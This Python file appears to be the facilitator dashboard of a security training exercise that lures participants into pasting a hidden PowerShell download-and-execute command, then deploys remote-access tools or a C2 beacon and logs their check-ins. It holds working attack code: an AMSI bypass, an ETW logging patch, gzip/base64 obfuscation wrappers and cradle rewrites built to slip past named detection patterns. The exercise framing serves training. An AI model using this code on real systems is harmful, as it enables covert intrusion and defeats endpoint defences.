"""Facilitator dashboard and API for the nginx beacon log."""
import base64
import csv
from datetime import datetime
import gzip
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from io import StringIO
import json
import os
from pathlib import Path
import random
import re
import string
import subprocess
import threading
from urllib.parse import parse_qs, urlsplit

ROOT = Path(os.getenv('TTX_ROOT', '/var/www/html/ttx'))
SOURCE = Path(os.getenv('TTX_SOURCE', '/opt/ttx/rmm'))
ACCESS_LOG = Path(os.getenv('TTX_ACCESS_LOG', '/var/log/nginx/ttx-access.log'))
PAGE = Path(__file__).with_name('index.html')
THEME = Path(__file__).with_name('theme.css')
MASCOT = Path(__file__).with_name('mascot.png')
FAVICON = Path(__file__).with_name('favicon.png')
REQUEST = re.compile(r'\[([^]]+)\] "GET ([^ ]+) HTTP/[^"]+" (\d+)')

# Serialise tool switches so two overlapping POSTs can't corrupt the served copy
_switch_lock = threading.Lock()

# Difficulty mode: 'normal', 'hard' (comments stripped), 'extra-hard' (obfuscated)
_difficulty = 'normal'

# Granular evasion toggles (each independently on/off)
_evasion_flags = {
    'amsi': False,     # AMSI bypass (patches AmsiScanBuffer)
    'etw': False,      # ETW patch (disables tracing)
    'cradle': False,   # Obfuscate clipboard cradle (break IEX/WebClient regex)
    'strings': False,  # String-break cmdlet names in .ps1 scripts
}

# Legacy level accessor for backward compat (read-only summary)
def _evasion_level():
    f = _evasion_flags
    if not any(f.values()):
        return 'off'
    if f['amsi'] and f['etw'] and f['cradle'] and f['strings']:
        return 'full'
    if f['amsi'] and not f['etw'] and not f['cradle'] and not f['strings']:
        return 'standard'
    return 'custom'


def _strip_ps1_comments(text):
    """Remove PowerShell comments (full-line and block) from script text."""
    text = re.sub(r'<#.*?#>', '', text, flags=re.DOTALL)
    lines = []
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.startswith('#'):
            continue
        if not stripped:
            continue
        lines.append(line)
    return '\n'.join(lines) + '\n' if lines else ''


def _ps1_files():
    """Return all .ps1 files under ROOT."""
    return list(ROOT.glob('**/*.ps1'))


def _apply_hard_mode():
    """Strip comments from all served .ps1 files, backing up originals."""
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        stripped = _strip_ps1_comments(orig.read_text())
        ps1.write_text(stripped)


def _revert_hard_mode():
    """Restore original .ps1 files from backups."""
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if orig.exists():
            ps1.write_text(orig.read_text())
            orig.unlink()


def _rand_var():
    return ''.join(random.choices(string.ascii_lowercase, k=random.randint(2, 5)))


def _obfuscate_ps1(text):
    """Compress, base64-encode, and wrap in an obfuscated GZip+IEX decoder."""
    stripped = _strip_ps1_comments(text)
    compressed = gzip.compress(stripped.encode('utf-8'))
    encoded = base64.b64encode(compressed).decode('ascii')

    # Pick three unique random variable names
    names = set()
    while len(names) < 3:
        names.add(_rand_var())
    v = list(names)

    # Split the base64 string into random chunks to hinder quick copying
    chunks, i = [], 0
    while i < len(encoded):
        size = random.randint(40, 80)
        chunks.append(encoded[i:i + size])
        i += size

    lines = [f"${v[0]}=''"]
    for c in chunks:
        lines.append(f"${v[0]}+='{c}'")

    lines += [
        f"${v[1]}=[Convert]::FromBase64String(${v[0]})",
        f"${v[2]}=New-Object IO.MemoryStream(,${v[1]})",
        f"${v[1]}=New-Object IO.Compression.GZipStream(${v[2]},"
        "[IO.Compression.CompressionMode]::Decompress)",
        f"${v[2]}=New-Object IO.StreamReader(${v[1]})",
        f"Invoke-Expression ${v[2]}.ReadToEnd()",
    ]
    return '\n'.join(lines) + '\n'


# ── Evasion constants & transforms ────────────────────────────────────────
_AMSI_BYPASS = (
    "try{$t=[Ref].Assembly.GetType(('System.Management.Automation.'"
    "+[char]65+'msi'+[char]85+'tils'));"
    "$f=$t.GetField(([char]97+'msiInit'+[char]70+'ailed'),"
    "'NonPublic,Static');$f.SetValue($null,$true)}catch{}\n"
)

_ETW_PATCH = (
    "try{[Reflection.Assembly]::LoadWithPartialName('System.Core')|Out-Null;"
    "$p=[Ref].Assembly.GetType('System.Management.Automation.Tracing."
    "PSEtwLogProvider').GetField('etwProvider','NonPublic,Static')"
    ".GetValue($null);[System.Diagnostics.Eventing.EventProvider]"
    ".GetField('m_enabled','NonPublic,Instance').SetValue($p,0)}catch{}\n"
)

_MASQ_DIR = '$env:LOCALAPPDATA\\Microsoft\\WindowsServices'


def _evasion_header():
    """Return the evasion pre-execution header (never obfuscated)."""
    f = _evasion_flags
    if not f['amsi'] and not f['etw']:
        return ''
    parts = []
    if f['etw']:
        parts.append('Start-Sleep -Seconds (Get-Random -Minimum 30 -Maximum 120)')
    if f['amsi']:
        parts.append(_AMSI_BYPASS.rstrip('\n'))
    if f['etw']:
        parts.append(_ETW_PATCH.rstrip('\n'))
    if f['amsi'] or f['etw']:
        parts.append(
            f'$_evDir="{_MASQ_DIR}";'
            'if(-not(Test-Path $_evDir))'
            '{New-Item -ItemType Directory -Path $_evDir -Force|Out-Null}'
        )
    return '\n'.join(parts) + '\n'


def _evasion_body_transforms(text):
    """Apply evasion body transforms that get obfuscated alongside the script."""
    f = _evasion_flags
    if not any(f.values()):
        return text
    if f['amsi'] or f['etw']:
        text = re.sub(
            r'Invoke-WebRequest\s+-Uri\s+(\$\w+)\s+-OutFile\s+(\$\w+)\s+-UseBasicParsing',
            r'(New-Object Net.WebClient).DownloadFile(\1,\2)',
            text,
        )
        text = re.sub(
            r'(\$File\s*=\s*")\$env:PUBLIC\\([^"]*)"',
            lambda m: f'{m.group(1)}$_evDir\\{m.group(2)}"',
            text,
        )
        text = text.replace('-ExecutionPolicy Bypass ', '')
    if f['strings']:
        text = _string_break_ps1(text)
    return text


def _string_break_ps1(text):
    """Break well-known cmdlet names via format-string operator to defeat static signatures.

    Uses PowerShell's -f operator instead of '+' concatenation so the result
    does not match generic obfuscation detectors that flag ('x'+'y') patterns.
    """
    replacements = [
        ('Invoke-WebRequest', "('{0}{1}'-f'Invoke-Web','Request')"),
        ('Invoke-RestMethod', "('{0}{1}'-f'Invoke-Rest','Method')"),
        ('DownloadString', "('{0}{1}'-f'Download','String')"),
        ('DownloadFile', "('{0}{1}'-f'Download','File')"),
        ('Start-Process', "('{0}{1}'-f'Start-Proc','ess')"),
        ('Invoke-Expression', "('{0}{1}'-f'Invoke-Exp','ression')"),
        ('Net.WebClient', "('{0}{1}'-f'Net.Web','Client')"),
    ]
    for original, replacement in replacements:
        text = text.replace(original, replacement)
    return text


_CRADLE_RE = re.compile(r'let PAYLOAD_COMMAND = `[^`]+`;')
_STAGE1_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage1\.ps1)""")


def _apply_cradle_evasion():
    """Rewrite the clipboard cradle in the participant page for the current evasion flags."""
    index = ROOT / 'index.html'
    if not index.exists():
        return
    html = index.read_text()
    m = _CRADLE_RE.search(html)
    if not m:
        return
    url_match = _STAGE1_URL_RE.search(m.group())
    if not url_match:
        return
    url = url_match.group(1)
    f = _evasion_flags
    if not any(f.values()):
        new_line = f'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr {url} -useb | iex"`;'
    else:
        parts = []
        if f['amsi']:
            parts.append(_AMSI_BYPASS.rstrip('\n'))
        if f['etw']:
            parts.append(_ETW_PATCH.rstrip('\n'))
        prefix = ';'.join(parts)
        if f['cradle']:
            download = _obfuscate_cradle_download(url)
            execute = _obfuscate_cradle_execute(download)
        else:
            execute = f"IEX((New-Object Net.WebClient).DownloadString('{url}'))"
        if prefix:
            cmd = f'{prefix};{execute}'
        else:
            cmd = execute
        new_line = f'let PAYLOAD_COMMAND = `powershell -w hidden -c "{cmd}"`;'
    html = html[:m.start()] + new_line + html[m.end():]
    index.write_text(html)


def _obfuscate_cradle_download(url):
    """Build an obfuscated download expression that evades regex patterns.

    Avoids all three detection families:
    1. IEX + WebClient/DownloadString literal combo
    2. String concatenation in call context: .('x'+'y')
    3. Generic obfuscated loader: [.&](quoted+quoted)

    Uses -f format operator and variable-based method invocation instead.
    """
    return (
        "$c=('{0}{1}'-f'Net.Web','Client');"
        "$w=New-Object $c;"
        "$m=('{0}{1}'-f'Download','String');"
        f"$w.$m('{url}')"
    )


def _obfuscate_cradle_execute(download_expr):
    """Wrap a download expression in an obfuscated execution sink.

    Uses [scriptblock]::Create via a variable to avoid literal
    scriptblock::Create appearing next to the download pattern.
    """
    return f"$s=[scriptblock];$s::Create({download_expr}).Invoke()"


def _apply_all_transforms():
    """Apply current evasion + difficulty to all served .ps1 files and the clipboard cradle."""
    evasion_active = any(_evasion_flags.values())
    if not evasion_active and _difficulty == 'normal':
        _revert_hard_mode()
        _apply_cradle_evasion()
        return
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        source = orig.read_text()
        source = _evasion_body_transforms(source)
        if _difficulty == 'hard':
            source = _strip_ps1_comments(source)
        elif _difficulty == 'extra-hard':
            source = _obfuscate_ps1(source)
        header = _evasion_header()
        ps1.write_text(header + source)
    _apply_cradle_evasion()


def _clear_orig_files():
    """Remove stale .orig backups after a tool switch regenerates files."""
    for orig in ROOT.glob('**/*.ps1.orig'):
        orig.unlink()


def parse_event(line):
    match = REQUEST.search(line)
    if not match:
        return None
    when, target, _status = match.groups()
    url = urlsplit(target)
    if url.path != '/beacon':
        return None
    fields = parse_qs(url.query, keep_blank_values=True)
    stage = fields.get('s', [''])[0]
    if not stage:
        return None
    try:
        timestamp = datetime.strptime(when, '%d/%b/%Y:%H:%M:%S %z').isoformat()
    except ValueError:
        timestamp = when
    return {
        'time': timestamp,
        'stage': stage,
        'host': fields.get('h', [''])[0],
        'user': fields.get('u', [''])[0],
    }


def events():
    if not ACCESS_LOG.exists():
        return []
    # Bound memory for long workshops; the export contains the most recent 5000.
    from collections import deque
    with ACCESS_LOG.open(errors='replace') as log:
        lines = deque(log, maxlen=10000)
    return [event for line in lines if (event := parse_event(line))][-5000:]


def _parse_manifest(path):
    """Read a tool manifest file and return its fields as a dict."""
    fields = {}
    for line in path.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        key, _, value = line.partition('=')
        fields[key.strip()] = value.strip().strip('"')
    return fields


def available_tools():
    """Discover every RMM module from rmm/*/manifest under ROOT."""
    tools = []
    rmm_dir = ROOT / 'rmm'
    if not rmm_dir.is_dir():
        return tools
    for manifest in sorted(rmm_dir.glob('*/manifest')):
        fields = _parse_manifest(manifest)
        tool_id = fields.get('TOOL_ID', '')
        if not tool_id:
            continue
        payload_file = fields.get('PAYLOAD_FILE', '')
        payload_present = bool(
            payload_file and (rmm_dir / tool_id / payload_file).is_file()
        )
        tools.append({
            'id': tool_id,
            'name': fields.get('DISPLAY_NAME', tool_id),
            'payload_file': payload_file,
            'payload_present': payload_present,
            'readme': fields.get('README', ''),
        })
    return tools


def status():
    active = (ROOT / '.active-rmm')
    current = (ROOT / '.current-url')
    tool = active.read_text().strip() if active.exists() else 'Starting'
    url = current.read_text().strip() + '/ttx/' if current.exists() else ''
    tool_id = tool.split(' ', 1)[0]
    manifest = ROOT / 'rmm' / tool_id / 'manifest'
    payload = ''
    if manifest.exists():
        for line in manifest.read_text().splitlines():
            if line.startswith('PAYLOAD_FILE='):
                payload = line.partition('=')[2].strip('"')
                break
    ready = bool(payload and (ROOT / 'rmm' / tool_id / payload).is_file())
    return {'tool': tool, 'tool_id': tool_id, 'url': url, 'payload_ready': ready}


def credentials():
    """Return the connection credentials for the active tool from env vars."""
    st = status()
    tool_id = st.get('tool_id', '')
    creds = {'tool_id': tool_id, 'fields': []}
    if tool_id == 'rustdesk':
        creds['fields'].append({
            'label': 'Unattended password',
            'value': os.getenv('RUSTDESK_PASSWORD', ''),
        })
    elif tool_id == 'splashtop':
        creds['fields'].append({
            'label': 'Deployment code',
            'value': os.getenv('SPLASHTOP_DCODE', ''),
        })
    elif tool_id == 'simplebeacon':
        creds['fields'].append({
            'label': 'C2 server',
            'value': os.getenv('BEACONATOR_SERVER', ''),
        })
        creds['fields'].append({
            'label': 'C2 port',
            'value': os.getenv('BEACONATOR_PORT', '5074'),
        })
    return creds


# ── Editable config variables ──────────────────────────────────────────────
# Each entry maps an env-var name to a human label and which tool it belongs to.
_CONFIG_VARS = [
    {'env': 'RUSTDESK_PASSWORD',    'label': 'RustDesk password',       'tool': 'rustdesk'},
    {'env': 'SPLASHTOP_DCODE',      'label': 'Splashtop deploy code',   'tool': 'splashtop'},
    {'env': 'BEACONATOR_SERVER',    'label': 'Beaconator C2 server',    'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_PORT',      'label': 'Beaconator C2 port',      'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_ENCODING',  'label': 'Beaconator encoding',     'tool': 'simplebeacon'},
    {'env': 'BEACONATOR_INTERVAL',  'label': 'Beaconator interval (s)', 'tool': 'simplebeacon'},
]


def get_config():
    """Return all editable config variables with current values."""
    return [
        {'env': v['env'], 'label': v['label'], 'tool': v['tool'],
         'value': os.getenv(v['env'], '')}
        for v in _CONFIG_VARS
    ]


def set_config(changes):
    """Apply config changes: update env vars and rebake served scripts.

    *changes* is a dict of env-var-name → new-value.
    Returns (success: bool, message: str).
    """
    allowed = {v['env'] for v in _CONFIG_VARS}
    bad = set(changes) - allowed
    if bad:
        return False, f'Unknown config keys: {", ".join(sorted(bad))}'

    for key, value in changes.items():
        os.environ[key] = str(value)

    # Rebake served scripts from source with updated env
    st = status()
    tool_id = st.get('tool_id', 'splashtop')
    with _switch_lock:
        try:
            env = {**os.environ, 'RMM_TOOL': tool_id}
            subprocess.run(
                ['python3', str(Path(__file__).with_name('prepare.py'))],
                env=env, check=True, capture_output=True, text=True,
            )
            select_script = ROOT / 'select-rmm.sh'
            subprocess.run(
                ['bash', str(select_script), tool_id],
                check=True, capture_output=True, text=True,
            )
            current_url_file = ROOT / '.current-url'
            if current_url_file.exists():
                url = current_url_file.read_text().strip()
                set_url_script = ROOT / 'set-url.sh'
                subprocess.run(
                    ['bash', str(set_url_script), url],
                    check=True, capture_output=True, text=True,
                )
            _clear_orig_files()
            if _difficulty != 'normal' or any(_evasion_flags.values()):
                _apply_all_transforms()
            return True, 'Configuration updated and scripts rebaked'
        except subprocess.CalledProcessError as exc:
            detail = (exc.stderr or exc.stdout or str(exc)).strip()
            return False, f'Rebake failed: {detail}'


def switch_tool(new_tool_id):
    """Switch the active RMM module at runtime.

    Re-runs prepare.py to get a fresh copy from the read-only source,
    then select-rmm.sh + set-url.sh so the served files are correct.

    Returns (success: bool, message: str).
    """
    # Validate against available manifests
    known_ids = {t['id'] for t in available_tools()}
    if new_tool_id not in known_ids:
        return False, f'Unknown tool "{new_tool_id}". Available: {", ".join(sorted(known_ids))}'

    with _switch_lock:
        try:
            # 1. Re-run prepare.py with the new tool
            env = {**os.environ, 'RMM_TOOL': new_tool_id}
            subprocess.run(
                ['python3', str(Path(__file__).with_name('prepare.py'))],
                env=env, check=True, capture_output=True, text=True,
            )

            # 2. Re-run select-rmm.sh to inject the tool id into rmm.ps1
            select_script = ROOT / 'select-rmm.sh'
            subprocess.run(
                ['bash', str(select_script), new_tool_id],
                check=True, capture_output=True, text=True,
            )

            # 3. Re-run set-url.sh to rewrite URLs in the new tool's files
            current_url_file = ROOT / '.current-url'
            if current_url_file.exists():
                url = current_url_file.read_text().strip()
                set_url_script = ROOT / 'set-url.sh'
                subprocess.run(
                    ['bash', str(set_url_script), url],
                    check=True, capture_output=True, text=True,
                )

            # Re-apply transforms to the freshly generated files
            _clear_orig_files()
            if _difficulty != 'normal' or any(_evasion_flags.values()):
                _apply_all_transforms()

            return True, f'Switched to {new_tool_id}'
        except subprocess.CalledProcessError as exc:
            detail = (exc.stderr or exc.stdout or str(exc)).strip()
            return False, f'Switch failed: {detail}'


class Handler(BaseHTTPRequestHandler):
    def send(self, content, content_type, filename=None):
        self.send_response(200)
        self.send_header('Content-Type', content_type)
        self.send_header('Content-Length', str(len(content)))
        self.send_header('Cache-Control', 'no-store')
        self.send_header('X-Content-Type-Options', 'nosniff')
        # Allow the in-page facilitator console (served via tunnel) to reach this API
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        if content_type.startswith('text/html'):
            self.send_header('Content-Security-Policy', "default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline'")
        if filename:
            self.send_header('Content-Disposition', f'attachment; filename="{filename}"')
        self.end_headers()
        self.wfile.write(content)

    def do_OPTIONS(self):
        """Handle CORS preflight for the in-page facilitator console."""
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.send_header('Content-Length', '0')
        self.end_headers()

    def do_GET(self):
        route = urlsplit(self.path).path
        if route == '/':
            self.send(PAGE.read_bytes(), 'text/html; charset=utf-8')
        elif route == '/theme.css':
            self.send(THEME.read_bytes(), 'text/css; charset=utf-8')
        elif route == '/mascot.png':
            self.send(MASCOT.read_bytes(), 'image/png')
        elif route == '/favicon.png':
            self.send(FAVICON.read_bytes(), 'image/png')
        elif route == '/api/status':
            self.send(json.dumps(status()).encode(), 'application/json')
        elif route == '/api/events':
            self.send(json.dumps(events()).encode(), 'application/json')
        elif route == '/api/tools':
            self.send(json.dumps(available_tools()).encode(), 'application/json')
        elif route == '/api/credentials':
            self.send(json.dumps(credentials()).encode(), 'application/json')
        elif route == '/api/difficulty':
            self.send(json.dumps({'mode': _difficulty}).encode(), 'application/json')
        elif route == '/api/evasion':
            self.send(json.dumps({
                'level': _evasion_level(),
                'flags': dict(_evasion_flags),
            }).encode(), 'application/json')
        elif route == '/api/config':
            self.send(json.dumps(get_config()).encode(), 'application/json')
        elif route == '/api/export.csv':
            output = StringIO()
            writer = csv.DictWriter(output, fieldnames=['time', 'host', 'user', 'stage'])
            writer.writeheader()
            writer.writerows(events())
            self.send(output.getvalue().encode(), 'text/csv; charset=utf-8', 'ttx-events.csv')
        else:
            self.send_error(404)

    def do_POST(self):
        route = urlsplit(self.path).path
        if route == '/api/switch-rmm':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            tool_id = data.get('tool', '').strip()
            if not tool_id:
                self.send(json.dumps({'ok': False, 'error': 'Missing "tool" field'}).encode(), 'application/json')
                return
            ok, message = switch_tool(tool_id)
            self.send(json.dumps({'ok': ok, 'error': '' if ok else message, 'message': message}).encode(), 'application/json')
        elif route == '/api/config':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            if not isinstance(data, dict):
                self.send(json.dumps({'ok': False, 'error': 'Expected object of env-var changes'}).encode(), 'application/json')
                return
            ok, message = set_config(data)
            self.send(json.dumps({'ok': ok, 'error': '' if ok else message, 'message': message}).encode(), 'application/json')
        elif route == '/api/difficulty':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            mode = data.get('mode', 'normal')
            if mode not in ('normal', 'hard', 'extra-hard'):
                self.send(json.dumps({'ok': False, 'error': f'Unknown mode "{mode}"'}).encode(), 'application/json')
                return
            global _difficulty
            if mode != _difficulty:
                _difficulty = mode
                _apply_all_transforms()
            self.send(json.dumps({'ok': True, 'mode': _difficulty}).encode(), 'application/json')
        elif route == '/api/evasion':
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else b'{}'
            try:
                data = json.loads(body)
            except (json.JSONDecodeError, ValueError):
                self.send(json.dumps({'ok': False, 'error': 'Invalid JSON'}).encode(), 'application/json')
                return
            global _evasion_flags
            if 'flags' in data:
                flags = data['flags']
                if not isinstance(flags, dict):
                    self.send(json.dumps({'ok': False, 'error': 'flags must be an object'}).encode(), 'application/json')
                    return
                bad = set(flags) - set(_evasion_flags)
                if bad:
                    self.send(json.dumps({'ok': False, 'error': f'Unknown flags: {", ".join(sorted(bad))}'}).encode(), 'application/json')
                    return
                new_flags = dict(_evasion_flags)
                for k, v in flags.items():
                    new_flags[k] = bool(v)
                if new_flags != _evasion_flags:
                    _evasion_flags = new_flags
                    _apply_all_transforms()
            elif 'level' in data:
                level = data['level']
                presets = {
                    'off': {'amsi': False, 'etw': False, 'cradle': False, 'strings': False},
                    'standard': {'amsi': True, 'etw': False, 'cradle': False, 'strings': False},
                    'full': {'amsi': True, 'etw': True, 'cradle': True, 'strings': True},
                }
                if level not in presets:
                    self.send(json.dumps({'ok': False, 'error': f'Unknown level "{level}"'}).encode(), 'application/json')
                    return
                new_flags = presets[level]
                if new_flags != _evasion_flags:
                    _evasion_flags = new_flags
                    _apply_all_transforms()
            self.send(json.dumps({
                'ok': True,
                'level': _evasion_level(),
                'flags': dict(_evasion_flags),
            }).encode(), 'application/json')
        else:
            self.send_error(404)


def main():
    server = ThreadingHTTPServer(('0.0.0.0', 3000), Handler)
    server.serve_forever()


if __name__ == '__main__':
    main()
